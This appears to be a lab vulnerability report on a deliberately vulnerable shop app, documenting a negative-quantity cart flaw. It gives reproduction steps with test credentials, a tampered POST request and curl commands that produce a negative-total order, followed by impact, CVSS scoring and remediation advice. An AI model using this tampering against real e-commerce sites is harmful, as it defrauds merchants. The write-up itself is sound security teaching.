# Business Logic — Negative-Quantity Cart

## 1. Vulnerability Title

**Business Logic Flaw: Negative-Quantity Cart Checkout (CWE-841)**

## 2. Description

ScalerKart's cart checkout system fails to validate that item quantities are positive. An attacker can add products to their cart, manipulate the quantity to a negative value, and proceed to checkout — resulting in an order with a **negative total**. In a real-world e-commerce application, this would allow an attacker to receive money back (refund) without ever making a purchase, or to offset the cost of expensive items with negative quantities of cheap ones.

The vulnerability exists because the server-side checkout logic in `cart_checkout()` calculates the total as `sum(item["price"] * item["quantity"])` without enforcing `quantity > 0`. The only check is `if total <= 0: report_solve(...)` — which confirms the exploit but doesn't prevent it. The order is **still created** with the negative total.

## 3. Steps to Reproduce

### Step 1: Login as customer1
Navigate to `http://localhost:3000/login` and login with:
- Username: `customer1`
- Password: `Customer123!`

### Step 2: Add a product to cart
Navigate to `http://localhost:3000/products`, click "View" on any product (e.g., Wireless Mouse at ₹799), and click "Add to Cart".

![Product page with Add to Cart button - screenshot to be added]

### Step 3: Manipulate cart quantity to negative
Using Burp Suite or browser developer tools, send a POST request to `/cart/update`:

```json
POST /cart/update HTTP/1.1
Content-Type: application/json

{"product_id": 1, "quantity": -1}
```

![Burp Suite showing POST request with quantity=-1](../images/business-logic-burp.png)

Alternatively, use curl:
```bash
curl -X POST http://localhost:3000/cart/update \
  -H "Content-Type: application/json" \
  -H "Cookie: session=<your-session>" \
  -d '{"product_id":1,"quantity":-1}'
```

### Step 4: View the cart with negative total
Navigate to `http://localhost:3000/cart`. The cart now shows:
- Wireless Mouse — Qty: -1 — Price: ₹-799.00
- **Total: ₹-799.00**

![Cart page showing negative total of -₹799.00](../images/business-loigc-cart.png)

### Step 5: Checkout with negative total
Send a POST request to `/cart/checkout`:

```bash
curl -X POST http://localhost:3000/cart/checkout \
  -H "Content-Type: application/json" \
  -H "Cookie: session=<your-session>"
```

Response:
```json
{"order_id": 3, "total": -799.0}
```

![Order placed with negative total -₹799.00](../images/business-logic-order-page.png)

## 4. Impact

| Category | Details |
|----------|---------|
| **Financial Loss** | Attackers can generate negative-value orders, effectively stealing money from the platform. Each negative order represents a liability. |
| **Inventory Distortion** | Negative quantities create negative inventory entries, corrupting stock management. |
| **Accounting Fraud** | Negative totals in the order system make revenue reconciliation impossible and can be exploited for money laundering. |
| **Trust Erosion** | Customers lose trust when they discover the platform can be manipulated for free products or refunds. |

**CVSS Vector**: AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N

| Metric | Value | Rationale |
|--------|-------|-----------|
| Attack Vector | Network (N) | Exploitable over HTTP |
| Attack Complexity | Low (L) | Simple API call with negative integer |
| Privileges Required | Low (L) | Any authenticated user (customer) |
| User Interaction | None (N) | No victim interaction needed |
| Scope | Unchanged (U) | Affects only the vulnerable component |
| Confidentiality | None (N) | No data exposure |
| Integrity | High (H) | Attacker can create fraudulent orders |
| Availability | None (N) | No denial of service |

**CVSS 3.1 Score: 6.5 (Medium)**

## 5. Remediation

### Immediate Fix (Server-Side Validation)

Add input validation in `cart_update()` function

### Defense-in-Depth

1. **Checkout validation**: Add the same check in `cart_checkout()` to catch any edge cases
2. **Database constraint**: Add `CHECK (quantity > 0)` to the `cart_items` table schema
3. **Type safety**: Use unsigned integers or enforce positive integers at the API boundary
4. **Audit logging**: Log all quantity updates for anomaly detection
5. **Automated testing**: Add a regression test that verifies negative quantities are rejected

### Why This Works

The fundamental flaw is **trusting client input without validation**. The `quantity` parameter comes directly from the client (HTTP request body) and is used in arithmetic without any bounds checking. Always validate that quantities, prices, and other numeric inputs fall within expected ranges before using them in business logic.

## 6. CVSS Score

**CVSS v3.1 Score: 6.5 (MEDIUM)**

**Vector String**: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`

Calculated using [https://www.first.org/cvss/calculator/3.1](https://www.first.org/cvss/calculator/3.1)
